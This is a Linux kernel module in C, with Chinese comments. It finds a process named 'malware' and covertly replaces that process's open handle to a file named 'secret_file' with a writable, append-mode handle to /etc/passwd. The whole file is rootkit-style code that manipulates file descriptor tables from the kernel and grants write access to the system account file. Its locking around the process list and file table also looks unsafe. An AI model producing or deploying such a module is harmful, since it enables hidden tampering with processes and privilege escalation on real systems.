#include <linux/module.h>
#include <linux/kernel.h>
#include <linux/init.h>
#include <linux/fs.h>
#include <linux/file.h>
#include <linux/slab.h>
#include <linux/uaccess.h>
#include <linux/sched.h>
#include <linux/sched/task.h>
#include <linux/fdtable.h>
#include <linux/dcache.h>
#include <linux/path.h>

#define TARGET_PROC_NAME "malware"
#define TARGET_FILE_NAME "secret_file"

static int hide_open_file(struct task_struct *task)
{
    struct files_struct *files;
    struct fdtable *fdt;
    struct file *file;
    struct file *old_file = NULL;
    int i, found = 0;
    char *filename;
    struct file *passwd_file = NULL;

    if (!task)
        return -EINVAL;

    // 获取文件描述符表
    files = task->files;
    if (!files)
        return -EINVAL;

    // 在持有自旋锁前分配内存并打开替代文件，避免原子上下文睡眠
    filename = kmalloc(PATH_MAX, GFP_KERNEL);
    if (!filename)
        return -ENOMEM;

    passwd_file = filp_open("/etc/passwd", O_RDWR | O_APPEND, 0);
    if (IS_ERR(passwd_file)) {
        int err = PTR_ERR(passwd_file);
        pr_err("打开 /etc/passwd 失败: %d\n", err);
        kfree(filename);
        return err;
    }

    // 锁定文件描述符表
    spin_lock(&files->file_lock);
    fdt = files_fdtable(files);
    if (!fdt) {
        spin_unlock(&files->file_lock);
        fput(passwd_file);
        kfree(filename);
        return -EINVAL;
    }

    for (i = 0; i < fdt->max_fds; i++) {
        char *buf;
        
        file = fdt->fd[i];
        if (!file)
            continue;

        buf = d_path(&file->f_path, filename, PATH_MAX);
        if (IS_ERR(buf))
            continue;

        if (strstr(buf, TARGET_FILE_NAME)) {
            pr_info("找到目标文件: %s (fd: %d)\n", buf, i);

            // TODO: 打开 /etc/passwd 作为替代
            old_file = file;
            fdt->fd[i] = passwd_file;

            pr_info("已将 fd %d 替换为 /etc/passwd\n", i);
            found = 1;
            break;
        }
    }

    spin_unlock(&files->file_lock);
    kfree(filename);

    if (found)
        fput(old_file);
    else
        fput(passwd_file);

    return found ? 0 : -ENOENT;
}

static int __init hidefile_init(void)
{
    struct task_struct *task;
    int ret = -ESRCH;

    pr_info("hide_file模块正在加载...\n");

    // 遍历所有进程，寻找目标进程
    for_each_process(task) {
        if (strcmp(task->comm, TARGET_PROC_NAME) == 0) {
            pr_info("找到目标进程 \"%s\" (pid: %d)\n", task->comm, task->pid);
            ret = hide_open_file(task);
            if (ret == 0)
                pr_info("文件替换成功。\n");
            else
                pr_warn("替换文件失败: %d\n", ret);
            break;
        }
    }

    if (ret == -ESRCH)
        pr_warn("未找到目标进程 \"%s\"。\n", TARGET_PROC_NAME);

    return 0;
}

static void __exit hidefile_exit(void)
{
    pr_info("hide_file模块已卸载。\n");
}

module_init(hidefile_init);
module_exit(hidefile_exit);

MODULE_LICENSE("GPL");
MODULE_AUTHOR("Your Name");
MODULE_DESCRIPTION("替换特定进程打开的指定文件");
